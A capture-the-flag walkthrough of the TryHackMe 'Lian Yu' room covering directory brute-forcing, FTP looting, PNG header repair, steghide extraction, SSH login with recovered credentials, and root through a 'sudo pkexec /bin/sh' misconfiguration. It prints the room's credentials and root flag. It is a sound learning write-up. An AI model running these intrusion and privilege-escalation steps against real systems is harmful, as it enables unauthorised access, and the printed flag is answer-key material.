# TryHackMe — Lian Yu

A walkthrough of **Lian Yu** on TryHackMe: brute-forcing a chain of hidden directories down to an encoded "ticket" file, raiding an FTP server for a stash of Arrow-themed loot, fixing a deliberately broken PNG header to recover a steganography passphrase, pulling a second user's credentials out of a hidden zip inside an image, and finishing with a `pkexec` sudo rule that hands over root.

| | |
|---|---|
| **Platform** | TryHackMe |
| **Room** | Lian Yu |
| **Difficulty** | Easy |
| **Category** | Linux |
| **Author** | MuhammadAnasRah |
| **Target IP** | `10.130.146.112` |
| **Attack box** | Kali Linux |
| **Connection** | TryHackMe OpenVPN |

---

## Table of Contents

- [Objective](#objective)
- [Setup](#setup)
- [Reconnaissance & Enumeration](#reconnaissance--enumeration)
- [Finding the Ticket](#finding-the-ticket)
- [Looting FTP](#looting-ftp)
- [Breaking the Steganography Chain](#breaking-the-steganography-chain)
- [User Access](#user-access)
- [Privilege Escalation](#privilege-escalation)
- [Flags](#flags)
- [Challenges Faced](#challenges-faced)
- [Key Takeaways](#key-takeaways)
- [Tools Used](#tools-used)
- [References](#references)

---

## Objective

Get user and root flags on a Linux box themed around Arrow's *Lian Yu* island, by chaining together directory brute-forcing, FTP loot, file-header repair, steganography, and a sudo misconfiguration.

## Setup

```bash
sudo openvpn <your-connection-file>.ovpn
ping -c 4 10.130.146.112
```

## Reconnaissance & Enumeration

```bash
nmap -sV 10.130.146.112
```

```
PORT    STATE SERVICE VERSION
21/tcp  open  ftp     vsftpd 3.0.2
22/tcp  open  ssh     OpenSSH 6.7p1 Debian 5+deb8u8 (protocol 2.0)
80/tcp  open  http    Apache httpd
111/tcp open  rpcbind 2-4 (RPC #100000)
```

<img width="1920" height="1080" alt="nmap" src="https://github.com/user-attachments/assets/0a9a15e4-4c15-433e-a52e-3c08dbbe6c7e" />


A quick `searchsploit rpcbind` only turned up denial-of-service proofs-of-concept — not useful here — so rpcbind was a dead end for exploitation, just one more open port to be aware of. With FTP open, the website and that port became the real focus.

```bash
gobuster dir -u http://10.130.146.112 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

That turned up an **`/island`** directory.

## Finding the Ticket

Browsing straight to `/island` didn't need gobuster — it rendered a page on its own:

> **"Ohhh Noo, Don't Talk..............**
> I wasn't Expecting You at this Moment. I will meet you there.
> You should find a way to **Lian_Yu** as we are planed. The Code Word is:
> **vigilante**"

A username, handed over outright: **`vigilante`**.

<img width="1920" height="1080" alt="island dicovery" src="https://github.com/user-attachments/assets/2c800504-ec2e-446e-a52f-086842e64c89" />


Running gobuster again, scoped to `/island`, turned up a subdirectory named **`2100`**:

```bash
gobuster dir -u http://10.130.146.112/island/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

<img width="1920" height="1080" alt="gobuster" src="https://github.com/user-attachments/assets/f0081dbb-5138-45fa-9e0b-d08b0f1454a8" />


Browsing to `/island/2100/` showed an "Oliver Queen" themed page with an embedded YouTube video, and — hidden in the page's HTML source — a comment:

```html
<!-- you can avail your .ticket here but how? -->
```

<img width="1920" height="1080" alt="ticket on source code" src="https://github.com/user-attachments/assets/c624a4c2-22ce-45f8-81f4-d356065f6fb1" />


That hint pointed straight at a targeted gobuster run for files ending in `.ticket`:

```bash
gobuster dir -u http://10.130.146.112/island/2100 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x ticket
```

That turned up **`green_arrow.ticket`**. Its contents weren't plain text — decoding it recovered a password tied to the `vigilante` codeword found earlier.

## Looting FTP

With a username (`vigilante`) and a decoded password in hand, the open FTP port from the nmap scan was the obvious next move:

```bash
ftp 10.130.146.112
# Username: vigilante
# Password: <decoded from green_arrow.ticket>
```

The FTP server held a small pile of loot, which I pulled down to the attack box:

```bash
mget *
```

```
aa.jpg
hello.txt
Leave_me_alone.png
new.png
Queen's_Gambit.png
README
username
username.txt
```

One of those files, `username.txt`, named the second account on the box directly: **slade**. The rest needed more digging.

## Breaking the Steganography Chain

### Fixing a broken PNG header

`Leave_me_alone.png` wouldn't open cleanly — the file's header had been deliberately altered, so tools that check magic bytes (rather than just trusting the extension) rejected it outright. Comparing the file's leading bytes against the real PNG signature (`89 50 4E 47 0D 0A 1A 0A`) in a hex editor and correcting the mismatch fixed it. Once it opened properly, the image turned out to be a meme of Slade Wilson with a caption:

> *"Just Leave me a lone, Here take it what you want"* — **password**

A password, handed over as a caption: `password`.

<img width="845" height="475" alt="with header" src="https://github.com/user-attachments/assets/1a55685f-31c4-4307-90d8-423726f8a0f2" />


### Steganography on aa.jpg

`aa.jpg` — a portrait shot, also of Slade Wilson — looked like an ordinary image on the surface, which made it the obvious steganography candidate given everything else in this room is hiding something. Running it through `steghide` with the password recovered from the fixed PNG pulled an entire zip archive out of it:

```bash
steghide extract -sf aa.jpg
Enter passphrase: password
wrote extracted data to "ss.zip".
```

```bash
unzip ss.zip
```

```
inflating: passwd.txt
inflating: shado
```
<img width="1714" height="874" alt="unzipping aa" src="https://github.com/user-attachments/assets/5f4000c4-f9ca-44e2-8c96-f21f719cf2b7" />


<img width="1200" height="1600" alt="aa" src="https://github.com/user-attachments/assets/4c5a3f72-deb1-48e9-a3c8-b7b501487882" />


The `shado` file held the actual password for the second account:

```bash
cat shado
```

```
M3tahuman
```

<img width="1714" height="874" alt="ssh passwd" src="https://github.com/user-attachments/assets/71abe425-4806-4e88-8b64-3f63d8d93b88" />

## User Access

With a username (`slade`, from `username.txt`) and a password (`M3tahuman`, from `shado`), SSH was the next stop. A first guess at the thematically obvious username, `oliver`, was rejected outright:

```bash
ssh oliver@<target-ip>
# Permission denied, please try again.

ssh slade@<target-ip>
# Password: M3tahuman
```

```
Way To SSH...
Loading.........Done..
Connecting To Lian_Yu  Happy Hacking

WELCOME2 LIAN_YU
slade@LianYu:~$
```

<img width="1714" height="874" alt="logging into slade ssh" src="https://github.com/user-attachments/assets/e98a9bb5-efe1-4332-9d7d-0adf701d7209" />


```bash
slade@LianYu:~$ cat user.txt
```

User flag captured.

## Privilege Escalation

A pre-staged exploit binary was already sitting in the home directory:

```bash
sudo /usr/bin/pkexec /home/slade/exploit
```

```
/home/slade/exploit: /lib/x86_64-linux-gnu/libc.so.6: version `GLIBC_2.33' not found (required by /home/slade/exploit)
/home/slade/exploit: /lib/x86_64-linux-gnu/libc.so.6: version `GLIBC_2.34' not found (required by /home/slade/exploit)
```

That binary expected a newer glibc than this box ships — and `slade` isn't allowed to install one:

```bash
sudo apt install glibc_2.34
# Sorry, user slade is not allowed to execute '/usr/bin/apt install glibc_2.34' as root on LianYu.
```

Rather than chase that dead end further, checking the actual sudo permissions directly turned up a much simpler path:

```bash
sudo -l
```

```
User slade may run the following commands on LianYu:
    (root) PASSWD: /usr/bin/pkexec
```

`slade` can run `pkexec` as root (with their own password, which I already had). That's enough on its own to get a root shell:

```bash
sudo pkexec /bin/sh
```

```
# ls
root.txt
# cat root.txt
```

<img width="1718" height="878" alt="root login and flag" src="https://github.com/user-attachments/assets/a987669e-028a-42dc-a46a-1644062b1b65" />


## Flags

| Flag | Location | Value | Status |
|---|---|---|---|
| User flag | `/home/slade/user.txt` | not recorded (captured during the session, but the output wasn't saved) | ✅ Captured |
| Root flag | `/root/root.txt` | `THM{MY_W0RD_I5_MY_B0ND_IF_I_ACC3PT_YOUR_CONTRACT_THEN_IT_WILL_BE_COMPL3TED_OR_I'LL_BE_D34D}` | ✅ Captured |

## Challenges Faced

| Problem | How I Handled It |
|---|---|
| Steganography was new to me | Used `steghide extract` against `aa.jpg` with the password recovered from an earlier image, which worked on the first try once the right passphrase was in hand |
| `Leave_me_alone.png` wouldn't open and gave a vague file-format error | Compared its actual bytes against the real PNG magic number in a hex editor and corrected the mismatch |
| A leftover privilege-escalation exploit binary failed with a GLIBC version error | Didn't chase installing a newer glibc (which slade wasn't permitted to do anyway) — checked `sudo -l` directly instead and found a much simpler path via `pkexec` |
| Chaining several small clues (a codeword, a numbered subdirectory, a hinted file extension, a password hidden in an image caption) into actual access | Worked through each discovery methodically with gobuster and treated every "dead" or broken file as a deliberate puzzle piece rather than noise |

## Key Takeaways

- **Enumeration is rarely a single step.** Getting from the homepage to a working set of credentials took three separate rounds of directory brute-forcing, each one narrowing down what to look for next.
- **A file that won't open isn't necessarily corrupted — it might be disguised.** Mangling a PNG's magic bytes is a simple, deliberate way to hide a file from tools that trust headers over content.
- **Steganography hides data, not access.** The breakthrough wasn't spotting `aa.jpg` — it was realizing a normal-looking portrait might be carrying an entire zip archive, and having the right passphrase to pull it out.
- **A failed exploit is still useful information.** The GLIBC error on the leftover binary wasn't a wall — it was a sign to stop relying on someone else's prepared exploit and check `sudo -l` directly, which turned out to have a much more direct route to root the whole time.

## Tools Used

- [Nmap](https://nmap.org/) — service enumeration
- [Gobuster](https://github.com/OJ/gobuster) — directory and file brute-forcing
- A hex editor — correcting the PNG header on `Leave_me_alone.png`
- [Steghide](https://steghide.sourceforge.net/) — extracting the hidden zip from `aa.jpg`
- `unzip` — unpacking `ss.zip` into `passwd.txt` and `shado`
- `pkexec` (via a sudo misconfiguration) — the final privilege-escalation route

## References

- [TryHackMe — Lian Yu](https://tryhackme.com/room/lianyu)
- [Steghide — Official Project](https://steghide.sourceforge.net/)
- [PNG File Signature — libpng.org](http://www.libpng.org/pub/png/spec/1.2/PNG-Structure.html)

---

*Part of an ongoing series of TryHackMe room writeups documenting my cybersecurity learning path.*

